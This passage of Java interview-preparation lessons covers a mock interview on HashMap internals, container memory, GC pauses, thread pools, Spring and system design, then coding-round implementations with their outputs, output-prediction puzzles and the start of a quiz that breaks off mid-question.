Fix: First show where the time goes, then talk about the language.
```

@@lesson Mock interview: Java and the JVM
Answer aloud before you read. The interviewer takes one word of your answer and goes one level deeper.

## Chain 1: a map that forgets
**We put an object into a `HashMap` and cannot find it again. What happened?**
Either `hashCode` is missing or does not fit `equals`, or a field that is part of the hash changed after the insert. The entry sits in the bucket of the old hash, and `get` looks into another one.

**How does the map find the bucket?**
It mixes the upper 16 bits of the hash into the lower ones with XOR, and takes the lowest bits as the index, because the table length is a power of two.

**A thousand keys have the same hash. How slow is it?**
The bucket becomes a red-black tree when a ninth node would join the chain and the table has at least 64 buckets. With `Comparable` keys a lookup is O(log n), otherwise it can be slower.

**Two threads write into it. What is the worst that can happen?**
Lost entries and a wrong size, without any exception. I use `ConcurrentHashMap`, and `merge` or `compute` instead of `get` followed by `put`.

A weak answer: "`HashMap` is O(1)", with no word about bad keys or threads.

## Chain 2: the pod that dies
**A pod restarts with exit code 137. The app log shows nothing. What do you check?**
137 is 128 + 9, so the process got `SIGKILL`. Probably the kernel, because of the memory limit. `kubectl describe pod` should say `OOMKilled`.

**The heap is only 60% full.**
The limit counts the whole process: heap, metaspace, code cache, thread stacks, direct buffers and GC tables. I start one pod with Native Memory Tracking and compare the committed values.

**You find 500 MB of direct buffers.**
They come from Netty or NIO and are not limited by `-Xmx`. I set `MaxDirectMemorySize` and look for buffers that are not released.

**Why not simply give a larger heap?**
That makes it worse. The heap takes the room that the other parts need. I would set it to about 60% of the limit.

A weak answer: "I increase `-Xmx`."

## Chain 3: the slow minutes
**p99 has spikes of 2 seconds, a few times per hour. Your plan?**
First compare the times with the GC log. If a `Pause Full` or a long young pause stands at the same moment, it is the heap. If not, I look at CPU throttling, locks and the database.

**It is `Pause Full (G1 Compaction Pause)`.**
G1 found no free regions. Either the live data has grown, so perhaps a leak, or the allocation is faster than the marking, or humongous objects break the heap into pieces. The lines before it show which.

**How do you tell a leak from a small heap?**
By the used heap after full collections over a day. A line that rises is a leak. A high but flat line means the heap is too small.

**Would ZGC solve it?**
It shortens the pauses, not the need for memory. With a leak it only fails later. With a healthy heap and a strict latency goal, it is a good choice, and I plan CPU for it.

A weak answer: a list of flags from a blog, before looking at the log.

## Chain 4: threads
**A pool has core 10, maximum 100 and a queue of 1,000. How many threads run at 500 waiting tasks?**
Ten. The pool fills the queue first and adds threads only when the queue is full.

**Is that good?**
For latency, no. The queue hides the overload. I take a short queue and a clear rejection, for example a 503.

**Why not replace it with virtual threads?**
If the tasks wait for I/O, I would. But then nothing limits the calls to the database. I add a semaphore or rely on the connection pool with a short timeout.

**What is pinning?**
The virtual thread cannot leave its carrier while it waits. Up to Java 23 this happened inside `synchronized`. Since 24 it is left mainly for native code and class initialisation.

A weak answer: "Virtual threads make the code faster."

## Chain 5: Spring and the database
**`@Transactional` is on the method, but there is no transaction.**
The call probably comes from the same object through `this`, so it does not pass the proxy. Other reasons: a private or final method, or an object made with `new`.

**It works now. After an exception, the data is still saved.**
Was it a checked exception? By default, only unchecked ones roll back. Or somebody caught it inside.

**The page with 100 orders runs 101 queries.**
N+1: the list, then one query for each lazy customer. I write a projection with a join, or set a batch size. And I add a test that counts statements.

**Under load: "Connection is not available". Do you raise the pool to 100?**
Not first. Little's law: 300 requests per second at 20 ms need 6 connections. If I need 100, something holds them too long, often an HTTP call inside the transaction.

A weak answer: "I set `FetchType.EAGER` everywhere."

## Chain 6: the design question
**Design a service that shows the cheapest of 8 partner prices within 500 ms.**
One virtual thread per partner, a deadline of 400 ms, and a semaphore for each partner. What has not answered by then is left out, and the page says so. Prices are cached for a minute.

**One partner always needs 5 seconds.**
Each request waits for the deadline, and the calls to this partner pile up. A circuit breaker stops calling it for some time.

**In which class does the request ID live, so that every log line has it?**
In a scoped value or, with older libraries, in a `ThreadLocal` that a filter sets and removes in `finally`. For subtasks I must pass it on.

**One pod handles how many requests?**
I calculate the memory: 1,000 requests per second for 0.4 s are 400 at a time. With 200 KB each this is 80 MB of live data, so the heap is not the limit. I would then test the connection limits of the partners.

A weak answer: `partners.parallelStream()`, which uses the common pool with one thread fewer than there are CPUs.

@@lesson Coding round: implement it in Java
Java interviews like to ask for the inside of the library: "write a HashMap", "write an iterator", "write a cache with a time limit". You know how these classes work from the earlier lessons. Here you build them.

## The tasks
Try each one for 25 to 35 minutes. Then compare.

```problems
java-hashmap | HashMap with resize and a fail-fast iterator | - | Hard core | Spread the hash, mask it with the length minus 1, chain the entries, double at 75%. A change counter makes the iterator fail fast. | Why can two threads lose entries during a resize?
java-ttl-lru | Generic LRU cache with a time limit | - | Medium core | LinkedHashMap in access order, a value with its end time, and a clock that the test controls. | What is the lock for, if every method is only a few lines?
java-collector | groupingBy written by hand | - | Hard | A Collector has four parts: supplier, accumulator, combiner, finisher. The inner collector fills one container per key. | When is the combiner called?
java-streams | Three stream tasks: second best per group, running gaps, inverted index | - | Medium core | flatMap to pairs, then groupingBy with a downstream collector. Use collectingAndThen to finish a group. | Which of them would you rather write as a loop?
java-immutable | Immutable class with a list, a date array and a builder | - | Medium core | Copy when values come in and when they go out. final fields alone do not protect what they point to. | What does a record give you, and what not?
java-eventbus | Small typed event bus | - | Medium | A map from the class of the event to its handlers. Class.cast at one place keeps the rest type-safe. | One handler throws. What about the others?
java-fanout | Ask many services at once, with a time limit and partial results | - | Hard core | One CompletableFuture per call, completeOnTimeout for each, allOf, then join. | Does the slow call stop when its time is over?
```

## Your own HashMap
**Say first**: null keys go to bucket 0, the length is always a power of two, chains are linked lists, no trees. Not safe for threads.

```java
import java.util.*;

public class Main {
    static final class MyMap<K, V> implements Iterable<K> {
        private static final class Node<K, V> {
            final int hash; final K key; V value; Node<K, V> next;
            Node(int hash, K key, V value, Node<K, V> next) { this.hash = hash; this.key = key; this.value = value; this.next = next; }
        }
        private Node<K, V>[] table = newTable(8);
        private int size, changes;

        @SuppressWarnings("unchecked")                         // Java cannot create a generic array
        private static <K, V> Node<K, V>[] newTable(int n) { return (Node<K, V>[]) new Node<?, ?>[n]; }

        private static int spread(Object key) {                // high bits take part too
            int h = key == null ? 0 : key.hashCode();
            return h ^ (h >>> 16);
        }
        private Node<K, V> find(Object key) {
            int h = spread(key);
            for (Node<K, V> n = table[h & (table.length - 1)]; n != null; n = n.next)
                if (n.hash == h && Objects.equals(n.key, key)) return n;
            return null;
        }
        V get(Object key) { Node<K, V> n = find(key); return n == null ? null : n.value; }

        V put(K key, V value) {
            Node<K, V> n = find(key);
            if (n != null) { V old = n.value; n.value = value; return old; }   // not a structural change
            if (size + 1 > table.length * 3 / 4) resize();
            int h = spread(key), i = h & (table.length - 1);
            table[i] = new Node<>(h, key, value, table[i]);
            size++; changes++;
            return null;
        }
        V remove(Object key) {
            int h = spread(key), i = h & (table.length - 1);
            for (Node<K, V> n = table[i], before = null; n != null; before = n, n = n.next) {
                if (n.hash != h || !Objects.equals(n.key, key)) continue;
                if (before == null) table[i] = n.next; else before.next = n.next;
                size--; changes++;
                return n.value;
            }
            return null;
        }
        private void resize() {
            Node<K, V>[] bigger = newTable(table.length * 2);
            for (Node<K, V> n : table) while (n != null) {
                Node<K, V> next = n.next;                      // remember the rest first
                int i = n.hash & (bigger.length - 1);          // the stored hash: no call of hashCode
                n.next = bigger[i];
                bigger[i] = n;
                n = next;
            }
            table = bigger;
        }
        @Override public Iterator<K> iterator() {
            return new Iterator<>() {
                private final int expected = changes;
                private int bucket = 0;
                private Node<K, V> next = advance(null);

                private Node<K, V> advance(Node<K, V> n) {
                    if (n != null) n = n.next;
                    while (n == null && bucket < table.length) n = table[bucket++];
                    return n;
                }
                @Override public boolean hasNext() { return next != null; }
                @Override public K next() {
                    if (changes != expected) throw new ConcurrentModificationException();
                    if (next == null) throw new NoSuchElementException();
                    K key = next.key;
                    next = advance(next);
                    return key;
                }
            };
        }
    }

    public static void main(String[] args) {
        MyMap<Integer, Integer> mine = new MyMap<>();
        Map<Integer, Integer> real = new HashMap<>();
        Random random = new Random(1);
        for (int i = 0; i < 200_000; i++) {                    // the same random steps on both
            Integer k = random.nextInt(5000);
            if (random.nextInt(3) > 0) assert Objects.equals(mine.put(k, i), real.put(k, i));
            else assert Objects.equals(mine.remove(k), real.remove(k));
        }
        Set<Integer> keys = new HashSet<>();
        for (Integer k : mine) keys.add(k);
        System.out.println("same: " + (keys.equals(real.keySet()) && mine.size == real.size()) + ", table " + mine.table.length);

        MyMap<String, Integer> small = new MyMap<>();
        small.put(null, 1); small.put("tea", 2);
        System.out.println(small.get(null) + " " + small.get("rice"));
        try {
            for (String k : small) small.remove(k);
        } catch (ConcurrentModificationException e) { System.out.println("changed during the loop"); }
    }
}
```

```
same: true, table 8192
1 null
changed during the loop
```

**Follow-ups**
- *Why a power of two?* `h & (n - 1)` is a cheap remainder, and after doubling an entry stays at `i` or moves to `i + old length`.
- *Why spread the hash?* The mask looks only at the low bits. Without it, keys that differ only in the high bits collide.
- *Two threads?* Both may write the same bucket head, and one entry is lost. In old versions (before Java 8) a resize could even build a circle, and `get` ran for ever.
- *`get` returns null: missing, or stored null?* You cannot know. That is why `containsKey` exists, and why `ConcurrentHashMap` forbids null.

## A cache with size and time limit
```java
import java.util.*;
import java.util.function.*;

public class Main {
    static final class Cache<K, V> {
        private record Entry<V>(V value, long end) {}
        private final Map<K, Entry<V>> map;
        private final long ttl;
        private final LongSupplier clock;

        Cache(int max, long ttl, LongSupplier clock) {
            if (max < 1) throw new IllegalArgumentException("max must be at least 1");
            this.ttl = ttl;
            this.clock = clock;
            this.map = new LinkedHashMap<>(16, 0.75f, true) {        // true: order by last use
                @Override protected boolean removeEldestEntry(Map.Entry<K, Entry<V>> eldest) { return size() > max; }
            };
        }
        synchronized Optional<V> get(K key) {
            Entry<V> e = map.get(key);                               // this read changes the order
            if (e == null) return Optional.empty();
            if (clock.getAsLong() - e.end() >= 0) { map.remove(key); return Optional.empty(); }
            return Optional.of(e.value());
        }
        synchronized void put(K key, V value) {
            map.put(key, new Entry<>(Objects.requireNonNull(value), clock.getAsLong() + ttl));
        }
    }

    public static void main(String[] args) {
        long[] now = {0};
        Cache<String, Integer> c = new Cache<>(2, 10, () -> now[0]);
        c.put("a", 1); c.put("b", 2);
        c.get("a");                                                  // a is used, so b is the oldest
        c.put("c", 3);
        System.out.println(c.get("a") + " " + c.get("b") + " " + c.get("c"));
        now[0] = 10;
        System.out.println(c.get("a"));
    }
}
```

```
Optional[1] Optional.empty Optional[3]
Optional.empty
```

- `get` in access order **writes** to the map. So a read lock is not enough, even for reading.
- Compare times as `now - end >= 0`, not `now >= end`. `System.nanoTime()` may overflow, and only the difference is safe.
- In production, use Caffeine. Say so, and say what it does better: a better choice of what to remove, and no single lock.

## groupingBy by hand, and three stream tasks
```java
import java.util.*;
import java.util.function.*;
import java.util.stream.*;

public class Main {
    record Sale(String city, String item, int cents) {}

    static <T, K, A, R> Collector<T, ?, Map<K, R>> groupBy(Function<? super T, ? extends K> key, Collector<? super T, A, R> inner) {
        return Collector.<T, Map<K, A>, Map<K, R>>of(
            TreeMap::new,                                                        // supplier: a new container
            (map, t) -> inner.accumulator().accept(
                map.computeIfAbsent(key.apply(t), k -> inner.supplier().get()), t),   // accumulator: one element
            (left, right) -> {                                                   // combiner: only in parallel streams
                right.forEach((k, a) -> left.merge(k, a, inner.combiner()));
                return left;
            },
            map -> {                                                             // finisher: A becomes R
                Map<K, R> out = new TreeMap<>();
                map.forEach((k, a) -> out.put(k, inner.finisher().apply(a)));
                return out;
            });
    }

    public static void main(String[] args) {
        List<Sale> sales = List.of(new Sale("Pune", "tea", 300), new Sale("Pune", "rice", 500), new Sale("Pune", "salt", 500),
                                   new Sale("Goa", "tea", 200), new Sale("Goa", "rice", 100));

        System.out.println(sales.parallelStream().collect(groupBy(Sale::city, Collectors.summingInt(Sale::cents))));

        // 1. Second highest different amount per city
        Map<String, Optional<Integer>> second = sales.stream().collect(Collectors.groupingBy(Sale::city, TreeMap::new,
            Collectors.collectingAndThen(Collectors.mapping(Sale::cents, Collectors.toSet()),
                set -> set.stream().sorted(Comparator.reverseOrder()).skip(1).findFirst())));
        System.out.println(second);

        // 2. Differences between neighbours
        int[] days = {3, 7, 8, 15};
        System.out.println(IntStream.range(1, days.length).mapToObj(i -> days[i] - days[i - 1]).toList());

        // 3. Inverted index: word to the numbers of its lines
        List<String> lines = List.of("tea and rice", "rice", "tea tea");
        Map<String, Set<Integer>> index = IntStream.range(0, lines.size()).boxed()
            .flatMap(i -> Arrays.stream(lines.get(i).split(" ")).map(w -> Map.entry(w, i)))
            .collect(Collectors.groupingBy(Map.Entry::getKey, TreeMap::new,
                Collectors.mapping(Map.Entry::getValue, Collectors.toCollection(TreeSet::new))));
        System.out.println(index);
    }
}
```

```
{Goa=300, Pune=1300}
{Goa=Optional[100], Pune=Optional[300]}
[4, 1, 7]
{and=[0], rice=[0, 1], tea=[0, 2]}
```

- The results of 1 and 3 go into variables first. Inside `println(...)` the compiler cannot choose between its overloads and reports a long error.
- "Second highest" has a trap: 500 appears twice in Pune. Ask whether equal amounts count once.
- A stream is a bad fit when an element needs its neighbour. Going over the index, as in 2, or a plain loop is honest.
- `TreeMap` does not allow a null key. `Collectors.groupingBy` does not either: it throws a `NullPointerException`.

## An immutable class with a builder
**Task.** An order with an ID, a list of items and an array of codes. Nobody may change it after it is built.

```java
import java.util.*;

public class Main {
    static final class Order {                                  // final: no subclass can add a setter
        private final String id;
        private final List<String> items;
        private final int[] codes;

        private Order(Builder b) {
            id = Objects.requireNonNull(b.id, "id");
            items = List.copyOf(b.items);                       // copy in
            codes = b.codes.clone();
            if (items.isEmpty()) throw new IllegalStateException("an order needs an item");   // check the copy
        }
        List<String> items() { return items; }                  // already immutable
        int[] codes() { return codes.clone(); }                 // copy out: an array can always be changed

        static Builder builder(String id) { return new Builder(id); }

        static final class Builder {
            private final String id;
            private final List<String> items = new ArrayList<>();
            private int[] codes = {};
            private Builder(String id) { this.id = id; }
            Builder item(String item) { items.add(item); return this; }
            Builder codes(int... codes) { this.codes = codes; return this; }
            Order build() { return new Order(this); }
        }
    }
    record Loose(List<String> items) {}
    record Tight(List<String> items) { Tight { items = List.copyOf(items); } }

    public static void main(String[] args) {
        int[] codes = {1, 2};
        Order.Builder b = Order.builder("A1").item("tea").codes(codes);
        Order order = b.build();
        codes[0] = 99; order.codes()[1] = 99; b.item("rice");   // three attacks
        System.out.println(order.items() + " " + Arrays.toString(order.codes()));

        List<String> list = new ArrayList<>(List.of("tea"));
        Loose loose = new Loose(list); Tight tight = new Tight(list);
        list.add("rice");
        System.out.println(loose + " " + tight);
        try { Order.builder("A2").build(); } catch (IllegalStateException e) { System.out.println(e.getMessage()); }
    }
}
```

```
[tea] [1, 2]
Loose[items=[tea, rice]] Tight[items=[tea]]
an order needs an item
```

A record is only **shallowly** immutable, as `Loose` shows. Copy first and check the copy afterwards: otherwise another thread can change the list between the check and the copy. The items themselves must be immutable too. `String` is.

## A typed event bus
```java
import java.util.*;
import java.util.concurrent.*;
import java.util.function.Consumer;

public class Main {
    static final class Bus {
        private final Map<Class<?>, List<Consumer<Object>>> handlers = new ConcurrentHashMap<>();

        <E> Runnable on(Class<E> type, Consumer<? super E> handler) {
            Consumer<Object> h = event -> handler.accept(type.cast(event));     // the only cast
            handlers.computeIfAbsent(type, t -> new CopyOnWriteArrayList<>()).add(h);
            return () -> handlers.get(type).remove(h);                          // call it to unsubscribe
        }
        void send(Object event) {
            List<RuntimeException> errors = new ArrayList<>();
            handlers.forEach((type, list) -> {
                if (!type.isInstance(event)) return;                            // also handlers for a supertype
                for (Consumer<Object> h : list)
                    try { h.accept(event); } catch (RuntimeException e) { errors.add(e); }
            });
            if (!errors.isEmpty()) {
                RuntimeException all = new RuntimeException(errors.size() + " handler failed");
                errors.forEach(all::addSuppressed);
                throw all;
            }
        }
    }
    sealed interface Event permits Paid, Shipped {}
    record Paid(int cents) implements Event {}
    record Shipped(String city) implements Event {}

    public static void main(String[] args) {
        Bus bus = new Bus();
        List<String> log = new ArrayList<>();
        Runnable stop = bus.on(Paid.class, p -> log.add("paid " + p.cents()));  // p is a Paid, no cast here
        bus.on(Event.class, e -> log.add("any"));
        bus.send(new Paid(300));
        stop.run();
        bus.send(new Paid(400));
        Collections.sort(log);
        System.out.println(log);
        bus.on(Shipped.class, s -> { throw new IllegalStateException(s.city()); });
        try { bus.send(new Shipped("Goa")); } catch (RuntimeException e) { System.out.println(e.getMessage() + ": " + e.getSuppressed()[0].getMessage()); }
    }
}
```

```
[any, any, paid 300]
1 handler failed: Goa
```

- `Class<E>` as a parameter is the answer to type erasure: the type exists at run time as an object.
- `CopyOnWriteArrayList` allows a handler to unsubscribe while the event is sent. A normal `ArrayList` would throw `ConcurrentModificationException`.
- The bus holds its handlers. A screen that never unsubscribes is a memory leak.

## Fan out with a time limit
**Task.** Ask four price services. Wait 200 ms at most. Return what you have.

```java
import java.util.*;
import java.util.concurrent.*;
import java.util.function.Supplier;

public class Main {
    record Result(String name, Integer price, String problem) {}

    static CompletableFuture<Result> ask(String name, Supplier<Integer> call, Executor pool, long ms) {
        return CompletableFuture.supplyAsync(call, pool)
            .thenApply(p -> new Result(name, p, null))
            .completeOnTimeout(new Result(name, null, "too slow"), ms, TimeUnit.MILLISECONDS)
            .exceptionally(e -> new Result(name, null, (e instanceof CompletionException ? e.getCause() : e).getMessage()));
    }
    static int price(int ms, int value) {
        try { Thread.sleep(ms); } catch (InterruptedException e) { Thread.currentThread().interrupt(); throw new IllegalStateException("stopped"); }
        if (value < 0) throw new IllegalStateException("no price");
        return value;
    }

    public static void main(String[] args) {
        ExecutorService pool = Executors.newVirtualThreadPerTaskExecutor();
        long start = System.nanoTime();
        List<CompletableFuture<Result>> all = List.of(                 // start all of them first
            ask("north", () -> price(20, 310), pool, 200),
            ask("south", () -> price(5000, 100), pool, 200),
            ask("east", () -> price(30, -1), pool, 200),
            ask("west", () -> price(40, 290), pool, 200));
        List<Result> results = all.stream().map(CompletableFuture::join).toList();   // then wait
        long ms = (System.nanoTime() - start) / 1_000_000;
        pool.shutdownNow();                                            // the slow call still runs: interrupt it

        results.forEach(System.out::println);
        System.out.println("best: " + results.stream().filter(r -> r.price() != null).min(Comparator.comparing(Result::price)).orElseThrow().name());
        System.out.println("in time: " + (ms < 1500));
    }
}
```

```
Result[name=north, price=310, problem=null]
Result[name=south, price=null, problem=too slow]
Result[name=east, price=null, problem=no price]
Result[name=west, price=290, problem=null]
best: west
in time: true
```

- **The classic mistake**: `supplyAsync(...)` and `join()` in the same stream pipeline. A stream handles one element at a time, so the calls run one after another. Collect the futures into a list first.
- `completeOnTimeout` ends the waiting, **not the work**. The HTTP client needs its own timeout, or slow calls pile up.
- Without your own executor the calls use the common pool, which the whole process shares.
- In a server, one executor lives as long as the program. Do not create one per request.

## Mistakes that cost points
- `==` between `Integer` objects, and `a - b` in a comparator.
- Raw types such as `new ArrayList()`. Write the generics.
- `catch (InterruptedException e) {}`. Set the flag again, or pass it on.
- A field that is `final` but points to a list of the caller.

## Problems on LeetCode
Solve these in Java and explain the library class that you chose.

```problems
706 | Design HashMap | design-hashmap | Easy | Show that you know HashMap inside: spread the hash, mask the index, chain, resize at 0.75.
146 | LRU Cache | lru-cache | Medium core | LinkedHashMap with access order and removeEldestEntry, then the version by hand.
1188 | Design Bounded Blocking Queue | design-bounded-blocking-queue | Medium core premium | ReentrantLock with two Conditions. Then explain why signal is enough here.
588 | Design In-Memory File System | design-in-memory-file-system | Hard premium | TreeMap for sorted names, and a sealed type for file and folder.
```

```real
Where: Price comparison, search pages and dashboards that ask several services for one answer.
Problem: One partner answered after 8 seconds. The page used `allOf(...).join()` without a limit, so every page took 8 seconds, although four of five answers were there.
Fix: A time limit for each call and a page that can show partial results. The HTTP client gets the same limit, so that the work ends too.
Problem: A shared `Order` object was put into a cache. One caller sorted its list for the screen, and all other callers saw the new order.
Fix: Copy in the constructor with `List.copyOf`. The caller that sorts now gets an exception in its first test.
```

@@lesson What does this print, and why? Java
These questions test if you know which decisions the compiler makes and which are made at run time. Cover the output and say your answer with the reason. All outputs below come from JDK 25.

## 1. null and two overloads
```java
public class Main {
    static String f(Object o) { return "Object"; }
    static String f(String s) { return "String"; }
    static String f(Object first, Object... more) { return "many"; }

    public static void main(String[] args) {
        Object text = "tea";
        System.out.println(f(null) + " " + f(text) + " " + f(1) + " " + f(text, 1));
    }
}
```

```
String Object Object many
```

**Why.** The compiler takes the **most specific** overload that fits: `String` is more specific than `Object`. For `text` it sees only the declared type `Object`. Varargs come last. With another overload `f(Integer)` or `f(Object...)`, the call `f(null)` would not compile: `null` also fits there, and neither is more specific.

**Correct.** Do not overload with types that are related. Give the methods different names.

## 2. An equals that nobody calls
```java
import java.util.*;

public class Main {
    static class Point {
        final int x;
        Point(int x) { this.x = x; }
        public boolean equals(Point other) { return other != null && x == other.x; }
        @Override public int hashCode() { return x; }
    }
    public static void main(String[] args) {
        Point a = new Point(1), b = new Point(1);
        Object c = b;
        System.out.println(a.equals(b) + " " + a.equals(c) + " " + List.of(a).contains(b));
    }
}
```

```
true false false
```

**Why.** `equals(Point)` is an **overload**, not an override. The compiler uses it only when both sides are declared as `Point`. Collections call `equals(Object)`.

**Correct.** Always write `@Override`. Then the compiler reports the mistake. Or use a record.

## 3. A Set of Short that never shrinks
```java
import java.util.*;

public class Main {
    public static void main(String[] args) {
        Set<Short> set = new HashSet<>();
        for (short i = 0; i < 100; i++) {
            set.add(i);
            set.remove(i - 1);
        }
        List<Integer> list = new ArrayList<>(List.of(3, 2, 1));
        list.remove(1);
        list.remove(Integer.valueOf(1));
        System.out.println(set.size() + " " + list);
    }
}
```

```
100 [3]
```

**Why.** `i - 1` is an `int`, so it is boxed to an `Integer`. An `Integer` never equals a `Short`. `remove(Object)` accepts everything, so the compiler is silent. For the list, `remove(int)` takes an **index** and `remove(Object)` a value.

**Correct.** `set.remove((short) (i - 1))`. And use `int` unless millions of values must be small.

## 4. The type of a conditional
```java
public class Main {
    public static void main(String[] args) {
        Object a = true ? 1 : 2.0;
        char x = 'X';
        int i = 0;
        System.out.println(a + " " + (true ? x : 0) + " " + (true ? x : i));
        Integer none = null;
        try {
            Integer b = false ? 1 : none;
            System.out.println(b);
        } catch (NullPointerException e) { System.out.println("NullPointerException"); }
    }
}
```

```
1.0 X 88
NullPointerException
```

**Why.** `? :` has **one** type for both sides. `int` and `double` become `double`. The constant `0` fits into a `char`, so the result is a `char`. The variable `i` does not, so the result is an `int`: 88. `int` and `Integer` become `int`, so `none` is unboxed.

**Correct.** Use the same type on both sides, or an `if`.

## 5. Fields and static methods have no polymorphism
```java
public class Main {
    static class Base {
        String name = "base";
        static String kind() { return "Base"; }
        String show() { return name; }
    }
    static class Child extends Base {
        String name = "child";
        static String kind() { return "Child"; }
        String own() { return name + "/" + super.name; }
    }
    public static void main(String[] args) {
        Child c = new Child();
        Base b = c;
        System.out.println(b.name + " " + ((Child) b).name + " " + c.show() + " " + c.own());
        System.out.println(Base.kind() + " " + Child.kind());
    }
}
```

```
base child base child/base
Base Child
```

**Why.** Only instance methods are chosen by the real object. A field is chosen by the **declared** type, and `Child` has two fields called `name`. `show()` is compiled in `Base` and reads the field of `Base`.

**Correct.** Private fields and one getter that can be overridden. Never repeat a field name.

## 6. An object made too early
```java
public class Main {
    static class Config {
        static final Config INSTANCE = new Config();
        static int base = 100;
        static final int LIMIT = 7;
        final int value = base + LIMIT;
    }
    public static void main(String[] args) {
        System.out.println(Config.INSTANCE.value + " " + new Config().value);
    }
}
```

```
7 107
```

**Why.** Static fields are initialised from top to bottom. When `INSTANCE` is built, `base` is still 0. `LIMIT` is a compile-time constant, so its 7 is written directly into the code.

**Correct.** Put the instance last, or make `base` a constant. An enum with one value avoids the question.

## 7. The constructor that calls down
```java
public class Main {
    static class Base {
        Base() { init(); }
        void init() {}
    }
    static class Child extends Base {
        String a = "set by the field";
        String b;
        @Override void init() { a = "set by init"; b = "set by init"; }
    }
    public static void main(String[] args) {
        Child c = new Child();
        System.out.println(c.a + " | " + c.b);
    }
}
```

```
set by the field | set by init
```

**Why.** The order is: constructor of `Base`, then the field initialisers of `Child`, then the body of the constructor of `Child`. `init()` runs before `a = "set by the field"`, and that line overwrites it. `b` has no initialiser, so it keeps its value.

**Correct.** A constructor calls only `private`, `static` or `final` methods.

## 8. Compound assignment casts silently
```java
public class Main {
    public static void main(String[] args) {
        short s = 1;
        s += 70_000;
        byte b = -1;
        b >>>= 1;
        int j = 5;
        j = j++ + ++j;
        System.out.println(s + " " + b + " " + j);
    }
}
```

```
4465 -1 12
```

**Why.** `s += x` means `s = (short) (s + x)`, so high bits are cut without a word. For `b`, -1 becomes an `int` with 32 ones, shifts to 31 ones, and the cast keeps the lowest eight: -1 again. `j++` gives 5 and makes `j` 6, `++j` gives 7, and 5 + 7 = 12. In Java this order is defined. In C it is undefined.

**Correct.** `Math.toIntExact` and `Math.addExact` for numbers from outside, and one change per line.

## 9. A product that is too large
```java
public class Main {
    public static void main(String[] args) {
        long micros = 24 * 60 * 60 * 1000 * 1000;
        System.out.println(micros + " " + 24L * 60 * 60 * 1000 * 1000);
        System.out.println(Math.abs(Integer.MIN_VALUE) + " " + (-7 / 2) + " " + (-7 % 2) + " " + Math.floorMod(-7, 2));
    }
}
```

```
500654080 86400000000
-2147483648 -3 -1 1
```

**Why.** The right side is calculated completely with `int` and overflows. Only the result becomes a `long`. And `+2147483648` does not exist as an `int`, so `abs` returns a negative number.

**Correct.** Start with a `long`: `24L * ...`. For a bucket, use `Math.floorMod(hash, n)` and not `Math.abs(hash) % n`.

## 10. A lazy stream
```java
import java.util.*;

public class Main {
    public static void main(String[] args) {
        List<String> list = new ArrayList<>(List.of("a", "b"));
        var stream = list.stream();
        list.add("c");
        System.out.println(stream.toList());

        System.out.println(List.of(1, 2, 3).stream().peek(x -> System.out.print("peek ")).count());
        System.out.println(List.of(1, 2, 3).stream().peek(x -> System.out.print("peek ")).filter(x -> x > 1).count());
    }
}
```

```
[a, b, c]
3
peek peek peek 2
```

**Why.** A stream of an `ArrayList` looks at the list only when the terminal operation starts. And since Java 9, `count()` may take the size directly, if no step can change the number of elements. Then `peek` never runs.

**Correct.** No side effects in `peek`. Do not change the source after you called `stream()`.

## 11. asList and arrays
```java
import java.util.*;

public class Main {
    public static void main(String[] args) {
        int[] numbers = {1, 2, 3};
        String[] names = {"b", "a"};
        List<String> view = Arrays.asList(names);
        Collections.sort(view);
        view.set(1, "z");
        System.out.println(Arrays.asList(numbers).size() + " " + Arrays.toString(names));
        try { view.add("c"); } catch (UnsupportedOperationException e) { System.out.println("cannot grow"); }
        System.out.println("a,b,,".split(",").length + " " + ",a".split(",").length + " " + "a,b,,".split(",", -1).length);
    }
}
```

```
1 [a, z]
cannot grow
2 2 4
```

**Why.** `Arrays.asList(int[])` makes a list with **one** element, the array, because generics do not work with `int`. For objects it is a view: writing goes through to the array, and the size is fixed. `split` drops empty strings at the end, but not at the start.

**Correct.** `Arrays.stream(numbers).boxed().toList()`, `new ArrayList<>(List.of(names))`, and `split(",", -1)` for data files.

## 12. Equal, but not the same
```java
import java.math.BigDecimal;
import java.util.*;

public class Main {
    public static void main(String[] args) {
        BigDecimal a = new BigDecimal("2.0"), b = new BigDecimal("2.00");
        System.out.println(a.equals(b) + " " + (a.compareTo(b) == 0));
        System.out.println(new HashSet<>(List.of(a, b)).size() + " " + new TreeSet<>(List.of(a, b)).size());
        System.out.println(new BigDecimal(0.1).equals(BigDecimal.valueOf(0.1)));
        Double nan = Double.NaN;
        System.out.println((Double.NaN == Double.NaN) + " " + nan.equals(Double.NaN) + " " + (0.0 == -0.0) + " " + Double.valueOf(0.0).equals(-0.0));
    }
}
```

```
false true
2 1
false
false true true false
```

**Why.** `equals` of `BigDecimal` also compares the number of decimals. `HashSet` uses `equals`, `TreeSet` uses `compareTo`, so they disagree. For `Double`, `equals` is made for use as a key: `NaN` equals itself, and 0.0 is not -0.0.

**Correct.** Compare amounts with `compareTo`, store them with a fixed number of decimals, and build them from a string.

## How to answer
1. Say who decides: the compiler (overloads, fields, types of expressions) or the running program (overridden methods).
2. Name the rule, then the output.
3. End with the version that nobody can misread.

```real
Where: Reviews of pull requests, and incident reports. Number 9 and number 2 are the ones that reach production most easily, because small test data does not show them.
Problem: A cache lived for `30 * 24 * 60 * 60 * 1000` milliseconds. The product overflowed to a negative number, so every entry was already expired. The database had full load, and the cache was always empty.
Fix: `Duration.ofDays(30)` instead of a product. Static analysis such as Error Prone reports the overflow of constants at build time.
```

@@quiz
? What does `javac` produce?
- Machine code for the current CPU
+ Bytecode for the JVM
- Source code with resolved generics
- A native executable with a small JVM
! The JIT compiler makes machine code later, while the program runs.
? A class loads fine, but its static block throws once. What do later uses report?
- `ClassNotFoundException`
- The original exception each time
- `NoSuchMethodError`, because the class has no methods
+ `NoClassDefFoundError`
! Only the first use throws `ExceptionInInitializerError` with the cause. Search the log for that one.
? Which error is typical for two versions of the same library?
- `StackOverflowError`
- `ClassCastException`
+ `NoSuchMethodError`
- `UnsupportedClassVersionError`
! The code was compiled against a version that has the method, and another version is on the class path.
? Why does a Java service often answer slowly just after the start?
- The heap must be filled first
- The garbage collector is off in the first minute
- Bytecode is downloaded from the JDK
+ Classes are loaded and hot code is still interpreted
! Send warm-up requests before the pod gets traffic.
? What is deoptimisation?
- Removing unused classes from the heap
- Turning the JIT off when the CPU is busy
+ Falling back to the interpreter because an assumption broke
- Reducing the heap after a full collection
! C2 bets on what it has seen. If a new class appears at a call, the compiled code is thrown away.
? Escape analysis helps because it can
- move long-lived objects to the stack of another thread
- skip the safepoint
+ remove an object that never leaves the method
- make every loop run in parallel
! The fields of the object become plain local values, so nothing is allocated.
? How large is an `Integer` object with the classic header?
